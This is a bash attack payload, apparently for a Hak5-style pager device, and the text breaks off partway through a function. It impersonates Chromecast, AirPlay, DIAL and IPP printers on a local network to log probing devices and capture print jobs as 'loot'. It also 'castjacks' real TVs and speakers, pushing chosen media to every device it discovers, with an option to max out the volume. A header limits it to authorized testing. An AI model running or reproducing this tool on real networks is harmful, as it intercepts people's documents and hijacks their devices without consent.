#!/bin/bash
# Title: Interdimensional Cable/Audio - one-shot cast blast to every device
# Description: Impersonates AirPlay, DIAL, Chromecast and IPP printers on mDNS/SSDP, logs discovery probes, captures print jobs, and can push media to nearby cast devices.
# Author: sinXne0
# Version: 1.4.0
# Category: user/interception
# Firmware: 2.0.0-stable or newer
# Requires: python3-light (python3-openssl for Chromecast castjack)
#
# Interdimensional Cable/Audio advertises a fake living-room display and printer on the local
# network, records every device that comes looking, and can castjack real
# Chromecast / AirPlay / DIAL / DLNA devices it finds.
#
# Modes
#   Honeypot  - answer mDNS and SSDP discovery, serve AirPlay / DIAL / IPP,
#               log probes and capture print documents.
#   Scan      - enumerate Chromecast, AirPlay, DIAL, DLNA and printer devices.
#   Castjack  - push a media URL to a discovered device (or every device).
#   Dry run   - show what castjack would send without sending it.
#   Stream    - serve a local file from the pager and push it to devices,
#               so they stream off the pager over the LAN (no internet).
#
# Authorization
#   This payload is for authorized security testing only. Run it only on
#   networks you own or have written permission to test. It is passive
#   discovery plus a local impersonation service; it does not attack Wi-Fi
#   encryption, deauthenticate clients, or modify other devices.
#
# LED States
#   Cyan solid   - discovering / scanning
#   Amber solid  - honeypot listening
#   Red solid    - castjack sending
#   Green solid  - operation complete
#   Red blink    - error
#   White        - idle / cleaned up
#
# Loot
#   /root/loot/interdimensional_cable/events.jsonl   all events (mDNS, SSDP, HTTP, jobs)
#   /root/loot/interdimensional_cable/ui.log         human-readable activity log
#   /root/loot/interdimensional_cable/printjobs/     raw IPP requests and captured documents
#   /root/loot/interdimensional_cable/scan_*.json    discovery results
#   /root/loot/interdimensional_cable/castjack_*.log castjack results
#
# Press A (or menu button) while the honeypot runs to stop it cleanly.

# === CONFIGURATION ===
LOOTDIR="${IDCABLE_LOOT:-/root/loot/interdimensional_cable}"
INPUT="${IDCABLE_INPUT:-/dev/input/event0}"
DIAL_APP="Browser"
DEFAULT_URL="http://example.com/media.mp4"

# Folder on the pager that holds media to stream, and the port the pager
# serves it on. /mmc survives a firmware upgrade, so media parked there is
# kept across resets. Drop files in with:  scp clip.mp4 root@<pager>:$MEDIADIR/
MEDIADIR="${IDCABLE_MEDIA:-/mmc/media/interdimensional_cable}"
SERVE_PORT="${IDCABLE_SERVE_PORT:-8000}"
SERVE_OUT="/tmp/idcable_serve.out"
SERVE_PID=""
MEDIA_FILE=""
MEDIA_NAME=""
# YouTube link/id used for Roku targets in the Blast mode (Roku can't take the
# hosted file, so it gets a YouTube video instead). Default = Rick Astley.
YT_RAW=""
YT_DEFAULT="https://youtu.be/2qBlE2-WL60"
LINKSFILE="$MEDIADIR/links.txt"
STREAMSFILE="$MEDIADIR/streams.txt"
MEDIA_IS_URL=""    # 1 when the file-cast source is an external URL, not a pager file
MEDIA_URL=""       # the external http(s) media URL when MEDIA_IS_URL=1
BLAST_LEAD_SLOW=4   # head start (s) for Roku/DIAL before the fast devices
BLAST_LEAD_MED=1    # extra pause (s) before DLNA/AirPlay
MAXVOL=""          # set to 1 to max volume on every cast target
BLAST_WAKE_WAIT=12  # seconds to let Wake-on-LAN devices boot before scanning

# === PATHS ===
SCRIPT_SOURCE="${BASH_SOURCE[0]:-$0}"
SCRIPT_DIR="$(cd "$(dirname "$SCRIPT_SOURCE")" 2>/dev/null && pwd)"
PAYLOAD_DIR=""
for candidate in "$SCRIPT_DIR" \
                 "/root/payloads/user/1personal/interdimensional_cable" \
                 "/mmc/root/payloads/user/1personal/interdimensional_cable"; do
    if [ -f "$candidate/mirrorcast.py" ]; then
        PAYLOAD_DIR="$candidate"
        break
    fi
done

ENGINE="$PAYLOAD_DIR/mirrorcast.py"
RUNLOG="/tmp/idcable_run.log"
SCANFILE="/tmp/idcable_scan.json"
SCANERR="/tmp/idcable_scan.err"
ENGINE_PID=""

# Discovery results (parallel arrays)
SCAN_KIND=()
SCAN_IP=()
SCAN_PORT=()
SCAN_NAME=()
SCAN_APPURL=()
SCAN_CTRL=()

CAST_LABEL=()
CAST_KIND=()
CAST_IP=()
CAST_PORT=()
CAST_NAME=()
CAST_APPURL=()
CAST_CTRL=()

# === CLEANUP ===
cleanup() {
    if [ -n "$ENGINE_PID" ] && kill -0 "$ENGINE_PID" 2>/dev/null; then
        kill -TERM "$ENGINE_PID" 2>/dev/null
        sleep 1
        kill -KILL "$ENGINE_PID" 2>/dev/null
    fi
    if [ -n "$SERVE_PID" ] && kill -0 "$SERVE_PID" 2>/dev/null; then
        kill -TERM "$SERVE_PID" 2>/dev/null
        sleep 1
        kill -KILL "$SERVE_PID" 2>/dev/null
    fi
    rm -f "$SCANFILE" "$SCANERR" "$RUNLOG" "$SERVE_OUT"
    LED WHITE 2>/dev/null
}
trap cleanup EXIT INT TERM

# === UI HELPERS ===
confirmed() {
    [ "$1" = "$DUCKYSCRIPT_USER_CONFIRMED" ] || [ "$1" = "true" ]
}

play_start()  { RINGTONE "start:d=4,o=5,b=200:c6,e6,g6" & }
play_capture(){ RINGTONE "cap:d=8,o=6,b=180:g,a,b" & }
play_done()   { RINGTONE "done:d=4,o=5,b=180:c6,e6,g6,c7" & }
play_fail()   { RINGTONE "fail:d=4,o=4,b=120:g,e,c" & }

count_events() {
    local file="$LOOTDIR/events.jsonl"
    if [ ! -f "$file" ]; then
        echo 0
        return
    fi
    wc -l < "$file" 2>/dev/null | tr -d ' '
}

count_events_of() {
    local kind="$1"
    local file="$LOOTDIR/events.jsonl"
    local n=0
    if [ ! -f "$file" ]; then
        echo 0
        return
    fi
    n=$(grep -c "\"kind\": \"$kind\"" "$file" 2>/dev/null) || n=0
    echo "${n:-0}"
}

# === NON-BLOCKING BUTTON CHECK ===
# A/B buttons arrive as BTN_SOUTH / BTN_EAST on the Pager input device.
check_for_stop() {
    local data type value keycode
    data=$(timeout 0.1 dd if="$INPUT" bs=16 count=1 2>/dev/null | hexdump -e '16/1 "%02x "' 2>/dev/null)
    [ -z "$data" ] && return 1
    type=$(echo "$data" | cut -d' ' -f9-10)
    value=$(echo "$data" | cut -d' ' -f13)
    keycode=$(echo "$data" | cut -d' ' -f11-12)
    if [ "$type" = "01 00" ] && [ "$value" = "01" ]; then
        if [ "$keycode" = "31 01" ] || [ "$keycode" = "30 01" ]; then
            return 0
        fi
    fi
    return 1
}

# === DEPENDENCIES ===
ensure_python() {
    if command -v python3 >/dev/null 2>&1; then
        return 0
    fi

    LOG "yellow" "python3 is not installed."
    resp=$(CONFIRMATION_DIALOG "Install python3-light now? (~3 MB)")
    confirmed "$resp" || return 1

    LOG "cyan" "Updating package lists..."
    opkg update >/dev/null 2>&1
    LOG "cyan" "Installing python3-light..."
    if opkg install python3-light >/tmp/idcable_opkg.log 2>&1; then
        if command -v python3 >/dev/null 2>&1; then
            LOG "green" "python3-light installed."
            return 0
        fi
    fi

    LOG "red" "Install failed. See /tmp/idcable_opkg.log"
    ALERT "python3-light install failed.\n\nRun manually:\nopkg update && opkg install python3-light"
    return 1
}

ssl_available() {
    python3 -c "import ssl; ssl.SSLContext" >/dev/null 2>&1
}

ensure_ssl() {
    if ssl_available; then
        return 0
    fi

    LOG "yellow" "Python ssl is missing."
    LOG "Chromecast castjack needs it;"
    LOG "AirPlay / DIAL / DLNA still work."
    LOG ""
    resp=$(CONFIRMATION_DIALOG "Install python3-openssl now? (~1 MB)")
    confirmed "$resp" || return 1

    opkg update >/dev/null 2>&1
    if opkg install python3-openssl >/tmp/idcable_ssl.log 2>&1 && ssl_available; then
        LOG "green" "python3-openssl installed."
        return 0
    fi

    LOG "yellow" "Could not install python3-openssl."
    LOG "Chromecast targets will report an error."
    return 1
}

# === INTERFACE PICKER ===
pick_interface() {
    local -a labels
    local name ip pick

    while true; do
        labels=()
        while IFS=$'\t' read -r name ip; do
            [ -z "$name" ] && continue
            case "$name" in
                *cli) labels+=("$name ($ip) - joined/client network") ;;
                br-lan|br-*) labels+=("$name ($ip) - Pager's own network") ;;
                *) labels+=("$name ($ip)") ;;
            esac
        done < <(python3 "$ENGINE" ifaces 2>/dev/null)

        if [ ${#labels[@]} -eq 0 ]; then
            ALERT "No interface has an IPv4 address.\n\nConfigure or connect an interface, then retry."
            resp=$(CONFIRMATION_DIALOG "Retry interface scan?")
            confirmed "$resp" || return 1
            continue
        fi

        pick=$(LIST_PICKER "Select interface" "${labels[@]}" "Refresh list")
        if [ -z "$pick" ]; then
            return 1
        fi
        if [ "$pick" = "Refresh list" ]; then
            continue
        fi

        IFACE="${pick%% (*}"
        IFACE_IP=$(python3 "$ENGINE" ifaces 2>/dev/null | awk -F'\t' -v n="$IFACE" '$1 == n { print $2; exit }')
        if [ -z "$IFACE_IP" ]; then
            ALERT "Interface $IFACE has no IPv4 address."
            continue
        fi
        return 0
    done
}

# === SCAN HELPERS ===
collect_scan() {
    local seconds="$1"
    local message="$2"
    local spinner rc

    : > "$SCANFILE"
    : > "$SCANERR"
    spinner=$(START_SPINNER "$message")
    python3 "$ENGINE" scan --iface "$IFACE" --loot "$LOOTDIR" \
        --seconds "$seconds" --json > "$SCANFILE" 2> "$SCANERR"
    rc=$?
    STOP_SPINNER "$spinner" >/dev/null 2>&1
    return $rc
}

load_scan_file() {
    local file="$1"
    local kind sip sport sname sapp sctrl

    SCAN_KIND=()
    SCAN_IP=()
    SCAN_PORT=()
    SCAN_NAME=()
    SCAN_APPURL=()
    SCAN_CTRL=()

    while IFS=$'\x1f' read -r kind sip sport sname sapp sctrl; do
        [ -z "$kind" ] && continue
        SCAN_KIND+=("$kind")
        SCAN_IP+=("$sip")
        SCAN_PORT+=("$sport")
        SCAN_NAME+=("$sname")
        SCAN_APPURL+=("$sapp")
        SCAN_CTRL+=("$sctrl")
    done < <(python3 - "$file" <<'PYEOF'
import json
import sys

try:
    with open(sys.argv[1], "r", encoding="utf-8", errors="replace") as f:
        data = json.load(f)
except Exception:
    data = []

for entry in data:
    kind = str(entry.get("type", "?"))
    ip = str(entry.get("ip", "") or "")
    port = str(entry.get("port", "") or "")
    name = str(entry.get("name") or entry.get("instance") or "")
    name = " ".join(name.split())[:52]
    app = str(entry.get("app_url", "") or "")
    ctrl = str(entry.get("control_url", "") or "")
    print("\x1f".join([kind, ip, port, name, app, ctrl]))
PYEOF
)
}

# Map a raw scan kind (+ port) to a friendly device type and whether the
# Blast can actually cast to it. Sets DEV_TYPE and DEV_CAST. Keep the castable
# kinds here in step with build_cast_targets() above.
device_profile() {
    local kind="$1" port="$2"
    case "$kind" in
        chromecast) DEV_TYPE="Chromecast";  DEV_CAST="castable (local file)" ;;
        airplay)    DEV_TYPE="AirPlay";      DEV_CAST="castable (local file)" ;;
        dlna)       DEV_TYPE="DLNA/UPnP TV"; DEV_CAST="castable (local file)" ;;
        kodi)       DEV_TYPE="Kodi";         DEV_CAST="castable (local file)" ;;
        roku)       DEV_TYPE="Roku";         DEV_CAST="castable (YouTube only)" ;;
        dial)
            if [ "$port" = "8060" ]; then
                DEV_TYPE="Roku";             DEV_CAST="castable (YouTube only)"
            else
                DEV_TYPE="DIAL display";     DEV_CAST="castable (local file)"
            fi ;;
        printer|ipp) DEV_TYPE="Printer (IPP)"; DEV_CAST="not a cast target" ;;
        *)           DEV_TYPE="$kind";         DEV_CAST="not a cast target" ;;
    esac
}

show_scan_results() {
    local i=0 castable=0 others shown=0
    local total=${#SCAN_KIND[@]}

    if [ "$total" -eq 0 ]; then
        LOG "yellow" "No cast or print devices answered."
        return 1
    fi

    # Count castable targets across every discovered device first.
    i=0
    while [ $i -lt $total ]; do
        device_profile "${SCAN_KIND[$i]}" "${SCAN_PORT[$i]}"
        case "$DEV_CAST" in castable*) castable=$((castable + 1)) ;; esac
        i=$((i + 1))
    done
    others=$((total - castable))

    LOG "green" "Found $total device(s) - $castable can be cast to:"

    # Cast targets first, every one of them (this is what the blast would hit).
    if [ $castable -gt 0 ]; then
        LOG "green" "Cast targets:"
        i=0
        while [ $i -lt $total ]; do
            device_profile "${SCAN_KIND[$i]}" "${SCAN_PORT[$i]}"
            case "$DEV_CAST" in
                castable*)
                    LOG "  $DEV_TYPE  ${SCAN_IP[$i]}:${SCAN_PORT[$i]}  ${SCAN_NAME[$i]}"
                    LOG "      $DEV_CAST" ;;
            esac
            i=$((i + 1))
        done
    fi

    # Then everything else, capped so the list stays readable on the Pager.
    LOG "Other devices (not cast targets):"
    if [ $others -eq 0 ]; then
        LOG "  (none)"
    else
        i=0
        while [ $i -lt $total ]; do
            device_profile "${SCAN_KIND[$i]}" "${SCAN_PORT[$i]}"
            case "$DEV_CAST" in
                castable*) ;;
                *)
                    if [ $shown -lt 10 ]; then
                        LOG "  $DEV_TYPE  ${SCAN_IP[$i]}:${SCAN_PORT[$i]}  ${SCAN_NAME[$i]}"
                        shown=$((shown + 1))
                    fi ;;
            esac
            i=$((i + 1))
        done
        [ $others -gt 10 ] && LOG "  ... $((others - 10)) more in the JSON log"
    fi
    return 0
}

scan_and_report() {
    local seconds="$1"
    local rc

    LED CYAN
    if ! collect_scan "$seconds" "Scanning for cast devices..."; then
        LED RED
        play_fail
        ALERT "Scan failed.\n\n$(head -n 3 "$SCANERR" 2>/dev/null)"
        LOG "red" "Scan error: $(head -n 2 "$SCANERR" 2>/dev/null)"
        return 1
    fi
    load_scan_file "$SCANFILE"
    LED GREEN
    show_scan_results || { LED AMBER; return 1; }
    play_capture
    return 0
}

# === HONEYPOT ===
run_honeypot() {
    local bait name dur_choice duration extra
    local events prints http engine_rc stopped_by_button

    bait=$(LIST_PICKER "Bait device" \
        "Living Room TV (Chromecast)" \
        "Office Printer (IPP)" \
        "Conference Display (DIAL)" \
        "Custom name")
    [ -z "$bait" ] && return

    case "$bait" in
        "Living Room TV"*) name="Living Room TV" ;;
        "Office Printer"*) name="Office Printer" ;;
        "Conference Display"*) name="Conference Display" ;;
        *)
            name=$(TEXT_PICKER "Device name" "Living Room TV")
            [ -z "$name" ] && return
            ;;
    esac

    dur_choice=$(LIST_PICKER "Run time" "15 minutes" "30 minutes" "60 minutes" "Until button stop")
    [ -z "$dur_choice" ] && return
    case "$dur_choice" in
        "15 minutes") duration=900 ;;
        "30 minutes") duration=1800 ;;
        "60 minutes") duration=3600 ;;
        *) duration=0 ;;
    esac

    extra=""
    resp=$(CONFIRMATION_DIALOG "Also bind AirPlay 7000 and IPP 631?\n\nThey are advertised either way. Binding them catches direct connections but may conflict with running services.")
    if confirmed "$resp"; then
        extra="--bind-defaults"
    fi

    mkdir -p "$LOOTDIR"
    LOG ""
    LOG "cyan" "Interdimensional Cable/Audio honeypot"
    LOG "  Interface: $IFACE ($IFACE_IP)"
    LOG "  Bait name: $name"
    LOG "  Loot: $LOOTDIR"
    LOG ""
    LOG "Answering mDNS + SSDP, serving DIAL,"
    LOG "AirPlay and IPP. Press A to stop."
    LOG ""

    LED AMBER
    play_start
    : > "$RUNLOG"
    ENGINE_PID=""
    python3 "$ENGINE" honeypot --iface "$IFACE" --loot "$LOOTDIR" \
        --name "$name" --duration "$duration" $extra >> "$RUNLOG" 2>&1 &
    ENGINE_PID=$!

    local ticks=0 last=""
    stopped_by_button=0
    while kill -0 "$ENGINE_PID" 2>/dev/null; do
        if check_for_stop; then
            stopped_by_button=1
            LOG "yellow" "Button pressed. Stopping honeypot..."
            kill -TERM "$ENGINE_PID" 2>/dev/null
            local wait_ticks=0
            while kill -0 "$ENGINE_PID" 2>/dev/null && [ $wait_ticks -lt 10 ]; do
                sleep 0.5
                wait_ticks=$((wait_ticks + 1))
            done
            kill -KILL "$ENGINE_PID" 2>/dev/null
            break
        fi

        ticks=$((ticks + 1))
        if [ $((ticks % 6)) -eq 0 ]; then
            last=$(tail -n 1 "$LOOTDIR/ui.log" 2>/dev/null)
            if [ -n "$last" ]; then
                LOG "cyan" "${last:0:88}"
            fi
            events=$(count_events)
            prints=$(count_events_of printjob)
            LOG "  events=$events print_jobs=$prints"
        fi
        sleep 1
    done

    wait "$ENGINE_PID" 2>/dev/null
    engine_rc=$?
    ENGINE_PID=""

    if [ "$stopped_by_button" != "1" ] && [ $engine_rc -ne 0 ]; then
        LED RED
        play_fail
        LOG "red" "Honeypot engine exited (rc=$engine_rc)."
        LOG "red" "$(tail -n 2 "$RUNLOG" 2>/dev/null | head -n 1)"
        ALERT "Honeypot engine failed.\n\n$(tail -n 3 "$RUNLOG" 2>/dev/null)\n\nSee $LOOTDIR/ui.log"
        return
    fi

    LED GREEN
    play_done

    events=$(count_events)
    prints=$(count_events_of printjob)
    http=$(count_events_of http)

    LOG ""
    LOG "green" "Honeypot stopped."
    LOG "  Events: $events"
    LOG "  HTTP requests: $http"
    LOG "  Print jobs: $prints"
    LOG "  Loot: $LOOTDIR"
    ALERT "Interdimensional Cable/Audio honeypot stopped\n\nEvents: $events\nHTTP requests: $http\nPrint jobs: $prints\n\nLoot:\n$LOOTDIR"
}

# === DISCOVERY ===
run_scan() {
    local seconds

    seconds=$(NUMBER_PICKER "Scan seconds (5-120)" "20")
    case $? in
        "${DUCKYSCRIPT_CANCELLED:-__cancelled}"|"${DUCKYSCRIPT_REJECTED:-__rejected}"|"${DUCKYSCRIPT_ERROR:-__error}")
            return
            ;;
    esac
    case "$seconds" in
        ''|*[!0-9]*) seconds=20 ;;
    esac
    [ "$seconds" -lt 5 ] && seconds=5
    [ "$seconds" -gt 120 ] && seconds=120

    mkdir -p "$LOOTDIR"
    LOG ""
    LOG "cyan" "Scanning $IFACE ($IFACE_IP) for $seconds seconds..."
    scan_and_report "$seconds"
    LOG ""
    LOG "Results saved under $LOOTDIR"
}

# === CASTJACK ===
build_cast_targets() {
    local i=0
    local n=0
    local label k

    CAST_LABEL=()
    CAST_KIND=()
    CAST_IP=()
    CAST_PORT=()
    CAST_NAME=()
    CAST_APPURL=()
    CAST_CTRL=()

    while [ $i -lt ${#SCAN_KIND[@]} ]; do
        case "${SCAN_KIND[$i]}" in
            chromecast|airplay|dial|dlna|kodi)
                n=$((n + 1))
                # A DIAL device on port 8060 is a Roku: route it to the Roku
                # ECP YouTube path instead of a (useless) raw-file DIAL launch.
                k="${SCAN_KIND[$i]}"
                [ "$k" = "dial" ] && [ "${SCAN_PORT[$i]}" = "8060" ] && k="roku"
                label="$n. [$k] ${SCAN_IP[$i]}:${SCAN_PORT[$i]} ${SCAN_NAME[$i]}"
                CAST_LABEL+=("$label")
                CAST_KIND+=("$k")
                CAST_IP+=("${SCAN_IP[$i]}")
                CAST_PORT+=("${SCAN_PORT[$i]}")
                CAST_NAME+=("${SCAN_NAME[$i]}")
                CAST_APPURL+=("${SCAN_APPURL[$i]}")
                CAST_CTRL+=("${SCAN_CTRL[$i]}")
                ;;
        esac
        i=$((i + 1))
        [ $n -ge 18 ] && break
    done
    return $n
}

push_one() {
    local index="$1"
    local dry="$2"
    local -a push_args

    push_args=(push --iface "$IFACE" --loot "$LOOTDIR" --url "$URL"
        --target "${CAST_IP[$index]}" --type "${CAST_KIND[$index]}"
        --port "${CAST_PORT[$index]}" --name "${CAST_NAME[$index]}"
        --app "$DIAL_APP")
    [ -n "${CAST_APPURL[$index]}" ] && push_args+=(--app-url "${CAST_APPURL[$index]}")
    [ -n "${CAST_CTRL[$index]}" ] && push_args+=(--control-url "${CAST_CTRL[$index]}")
    [ -n "$YT_RAW" ] && push_args+=(--youtube "$YT_RAW")
    [ -n "$MAXVOL" ] && push_args+=(--max-volume)
    [ "$dry" = "1" ] && push_args+=(--dry-run)

    LOG "cyan" "-> ${CAST_KIND[$index]} ${CAST_IP[$index]}:${CAST_PORT[$index]}"
    timeout 40 python3 "$ENGINE" "${push_args[@]}" >> "$RUNLOG" 2>&1
    return $?
}

run_castjack() {
    local dry="$1"
    local seconds pick resp num total ok rc i
    local -a choices

    URL=$(TEXT_PICKER "Media URL to push" "$DEFAULT_URL")
    [ -z "$URL" ] && return
    case "$URL" in
        http://*|https://*) ;;
        *)
            ALERT "The URL must start with http:// or https://"
            return
            ;;
    esac

    seconds=$(NUMBER_PICKER "Discovery seconds (5-60)" "15")
    case $? in
        "${DUCKYSCRIPT_CANCELLED:-__cancelled}"|"${DUCKYSCRIPT_REJECTED:-__rejected}"|"${DUCKYSCRIPT_ERROR:-__error}")
            return
            ;;
    esac
    case "$seconds" in
        ''|*[!0-9]*) seconds=15 ;;
    esac
    [ "$seconds" -lt 5 ] && seconds=5
    [ "$seconds" -gt 60 ] && seconds=60

    mkdir -p "$LOOTDIR"
    LED CYAN
    if ! collect_scan "$seconds" "Finding cast targets..."; then
        LED RED
        play_fail
        ALERT "Discovery failed.\n\n$(head -n 3 "$SCANERR" 2>/dev/null)"
        return
    fi
    load_scan_file "$SCANFILE"

    build_cast_targets
    total=$?
    if [ "$total" -eq 0 ]; then
        LED AMBER
        ALERT "No Chromecast, AirPlay, DIAL or DLNA devices found."
        LOG "yellow" "No castjack-capable targets."
        return
    fi

    choices=("${CAST_LABEL[@]}" "All $total target(s)" "Rescan" "Cancel")
    pick=$(LIST_PICKER "Push to target" "${choices[@]}")
    [ -z "$pick" ] && return

    if [ "$pick" = "Cancel" ]; then
        return
    fi
    if [ "$pick" = "Rescan" ]; then
        run_castjack "$dry"
        return
    fi

    if [ "$pick" = "All $total target(s)" ]; then
        if [ "$dry" != "1" ]; then
            resp=$(CONFIRMATION_DIALOG "Push this URL to all $total cast devices?\n\n$URL")
            confirmed "$resp" || return
            for i in "${CAST_KIND[@]}"; do
                if [ "$i" = "chromecast" ]; then
                    ensure_ssl
                    break
                fi
            done
        fi
        : > "$RUNLOG"
        LED RED
        ok=0
        i=0
        while [ $i -lt $total ]; do
            push_one "$i" "$dry"
            rc=$?
            [ $rc -eq 0 ] && ok=$((ok + 1))
            i=$((i + 1))
        done
    else
        num="${pick%%.*}"
        case "$num" in
            ''|*[!0-9]*) return ;;
        esac
        num=$((num - 1))
        if [ "$num" -lt 0 ] || [ "$num" -ge "$total" ]; then
            return
        fi

        if [ "$dry" != "1" ]; then
            resp=$(CONFIRMATION_DIALOG "Push this URL to ${CAST_LABEL[$num]}?\n\n$URL\n\nThis changes what the device is playing.")
            confirmed "$resp" || return
            if [ "${CAST_KIND[$num]}" = "chromecast" ]; then
                ensure_ssl
            fi
        fi
        : > "$RUNLOG"
        LED RED
        push_one "$num" "$dry"
        if [ $? -eq 0 ]; then ok=1; else ok=0; fi
        total=1
    fi

    LED GREEN
    play_done
    LOG ""
    if [ "$dry" = "1" ]; then
        LOG "green" "Dry run complete. $ok of $total reachable."
    else
        LOG "green" "Castjack complete. $ok of $total succeeded."
    fi
    while IFS= read -r line; do
        [ -n "$line" ] && LOG "  $line"
    done < "$RUNLOG"
    LOG "  Loot: $LOOTDIR"

    if [ "$dry" = "1" ]; then
        ALERT "Interdimensional Cable/Audio dry run\n\nReachable: $ok of $total\n\nNo media was sent.\nLoot: $LOOTDIR"
    else
        ALERT "Interdimensional Cable/Audio castjack\n\nSucceeded: $ok of $total\n\nLoot:\n$LOOTDIR"
    fi
}

# === LOCAL FILE STREAMING ===
# Pick a file from the media folder, serve it from the pager, and push that
# local URL to cast devices so they stream straight off the pager over the
# LAN (no internet needed).
pick_media_file() {
    mkdir -p "$MEDIADIR"
    local -a files labels streams streamlabels
    local f line lbl u
    MEDIA_IS_URL=""; MEDIA_URL=""
    while IFS= read -r f; do
        [ -z "$f" ] && continue
        files+=("$f")
        labels+=("$(basename "$f")")
    done < <(find "$MEDIADIR" -maxdepth 1 -type f \
        \( -iname '*.mp4' -o -iname '*.m4v' -o -iname '*.mov' \
           -o -iname '*.mkv' -o -iname '*.webm' -o -iname '*.mp3' \
           -o -iname '*.m4a' -o -iname '*.aac' -o -iname '*.wav' \
           -o -iname '*.ogg' -o -iname '*.jpg' -o -iname '*.jpeg' \
           -o -iname '*.png' \) 2>/dev/null | sort)

    # Saved external stream URLs (label|url per line).
    if [ -f "$STREAMSFILE" ]; then
        while IFS= read -r line; do
            case "$line" in ''|'#'*) continue ;; esac
            case "$line" in
                *'|'*) lbl="${line%%|*}"; u="${line#*|}" ;;
                *) lbl="$line"; u="$line" ;;
            esac
            [ -z "$u" ] && continue
            streams+=("$u"); streamlabels+=("$lbl")
        done < "$STREAMSFILE"
    fi

    # The file-cast devices (Chromecast/DLNA/AirPlay) can play a file hosted on
    # the pager OR any direct http(s) media URL they fetch themselves, so offer
    # both, plus saved stream URLs. (Cancel keeps LIST_PICKER at >=2 options.)
    local pick
    pick=$(LIST_PICKER "Select media to cast" "${labels[@]}" "${streamlabels[@]}" "Type a stream URL (http/https)" "Cancel")
    [ -z "$pick" ] && return 1
    [ "$pick" = "Cancel" ] && return 1

    if [ "$pick" = "Type a stream URL (http/https)" ]; then
        local newu resp nm
        newu=$(TEXT_PICKER "Paste a direct media URL (.mp4/.m3u8/...)" "https://")
        case "$newu" in ''|'https://'|'http://') return 1 ;; esac
        case "$newu" in
            http://*|https://*) ;;
            *) ALERT "That is not an http:// or https:// URL."; return 1 ;;
        esac
        MEDIA_IS_URL=1; MEDIA_URL="$newu"; MEDIA_NAME="$newu"; MEDIA_FILE=""
        resp=$(CONFIRMATION_DIALOG "Save this stream URL in the pager for next time?")
        if confirmed "$resp"; then
            nm=$(TEXT_PICKER "Name for this stream" "my stream")
            [ -z "$nm" ] && nm="$newu"
            nm=$(printf '%s' "$nm" | tr '|' ' ')
            printf '%s|%s\n' "$nm" "$newu" >> "$STREAMSFILE"
        fi
        return 0
    fi

    # A saved stream URL?
    local i=0
    while [ $i -lt ${#streamlabels[@]} ]; do
        if [ "${streamlabels[$i]}" = "$pick" ]; then
            MEDIA_IS_URL=1; MEDIA_URL="${streams[$i]}"; MEDIA_NAME="${streamlabels[$i]}"; MEDIA_FILE=""
            return 0
        fi
        i=$((i + 1))
    done

    # A local pager file.
    i=0
    while [ $i -lt ${#labels[@]} ]; do
        if [ "${labels[$i]}" = "$pick" ]; then
            MEDIA_IS_URL=""; MEDIA_FILE="${files[$i]}"; MEDIA_NAME="${labels[$i]}"
            return 0
        fi
        i=$((i + 1))
    done
    return 1
}

start_media_server() {
    # Launch the engine's serve mode and read back the URL it is serving.
    : > "$SERVE_OUT"
    SERVE_PID=""
    python3 "$ENGINE" serve --iface "$IFACE" --loot "$LOOTDIR" \
        --dir "$MEDIADIR" --file "$MEDIA_NAME" --port "$SERVE_PORT" \
        >> "$SERVE_OUT" 2>&1 &
    SERVE_PID=$!

    URL=""
    local tries=0
    while [ $tries -lt 40 ]; do
        URL=$(grep -m1 '^SERVE_URL' "$SERVE_OUT" 2>/dev/null | cut -f2)
        [ -n "$URL" ] && break
        if ! kill -0 "$SERVE_PID" 2>/dev/null; then
            break
        fi
        sleep 0.25
        tries=$((tries + 1))
    done

    [ -n "$URL" ]
}

stop_media_server() {
    if [ -n "$SERVE_PID" ] && kill -0 "$SERVE_PID" 2>/dev/null; then
        kill -TERM "$SERVE_PID" 2>/dev/null
        local w=0
        while kill -0 "$SERVE_PID" 2>/dev/null && [ $w -lt 8 ]; do
            sleep 0.5
            w=$((w + 1))
        done
        kill -KILL "$SERVE_PID" 2>/dev/null
    fi
    SERVE_PID=""
}

run_caststream() {
    local seconds pick total num resp i ok rc line
    local -a choices sel

    # 1. pick the file to stream from the pager
    pick_media_file || return

    # 2. discover cast devices (same discovery the castjack uses)
    seconds=$(NUMBER_PICKER "Discovery seconds (5-60)" "15")
    case $? in
        "${DUCKYSCRIPT_CANCELLED:-__cancelled}"|"${DUCKYSCRIPT_REJECTED:-__rejected}"|"${DUCKYSCRIPT_ERROR:-__error}")
            return
            ;;
    esac
    case "$seconds" in
        ''|*[!0-9]*) seconds=15 ;;
    esac
    [ "$seconds" -lt 5 ] && seconds=5
    [ "$seconds" -gt 60 ] && seconds=60

    mkdir -p "$LOOTDIR"
    LED CYAN
    if ! collect_scan "$seconds" "Finding cast targets..."; then
        LED RED
        play_fail
        ALERT "Discovery failed.\n\n$(head -n 3 "$SCANERR" 2>/dev/null)"
        return
    fi
    load_scan_file "$SCANFILE"

    build_cast_targets
    total=$?
    if [ "$total" -eq 0 ]; then
        LED AMBER
        ALERT "No Chromecast, AirPlay, DIAL or DLNA devices found."
        LOG "yellow" "No castjack-capable targets."
        return
    fi

    choices=("${CAST_LABEL[@]}" "All $total target(s)" "Rescan" "Cancel")
    pick=$(LIST_PICKER "Stream '$MEDIA_NAME' to" "${choices[@]}")
    [ -z "$pick" ] && return
    [ "$pick" = "Cancel" ] && return
    if [ "$pick" = "Rescan" ]; then
        run_caststream
        return
    fi

    # 3. work out which targets were chosen
    sel=()
    if [ "$pick" = "All $total target(s)" ]; then
        resp=$(CONFIRMATION_DIALOG "Stream this file from the pager to all $total device(s)?\n\n$MEDIA_NAME")
        confirmed "$resp" || return
        i=0
        while [ $i -lt $total ]; do
            sel+=("$i")
            i=$((i + 1))
        done
    else
        num="${pick%%.*}"
        case "$num" in
            ''|*[!0-9]*) return ;;
        esac
        num=$((num - 1))
        if [ "$num" -lt 0 ] || [ "$num" -ge "$total" ]; then
            return
        fi
        resp=$(CONFIRMATION_DIALOG "Stream '$MEDIA_NAME' from the pager to:\n${CAST_LABEL[$num]}?\n\nThis changes what the device is playing.")
        confirmed "$resp" || return
        sel=("$num")
    fi

    # Chromecast needs python ssl; install it once if any target is a Chromecast.
    for i in "${sel[@]}"; do
        if [ "${CAST_KIND[$i]}" = "chromecast" ]; then
            ensure_ssl
            break
        fi
    done

    # 4. set the cast source: an external URL the devices fetch themselves, or a
    #    file served from the pager.
    LED AMBER
    LOG ""
    if [ -n "$MEDIA_IS_URL" ]; then
        URL="$MEDIA_URL"
        LOG "green" "Casting external stream URL:"
        LOG "  $URL"
    else
        LOG "cyan" "Starting local media server on $IFACE ($IFACE_IP)..."
        if ! start_media_server; then
            LED RED
            play_fail
            LOG "red" "Media server did not start."
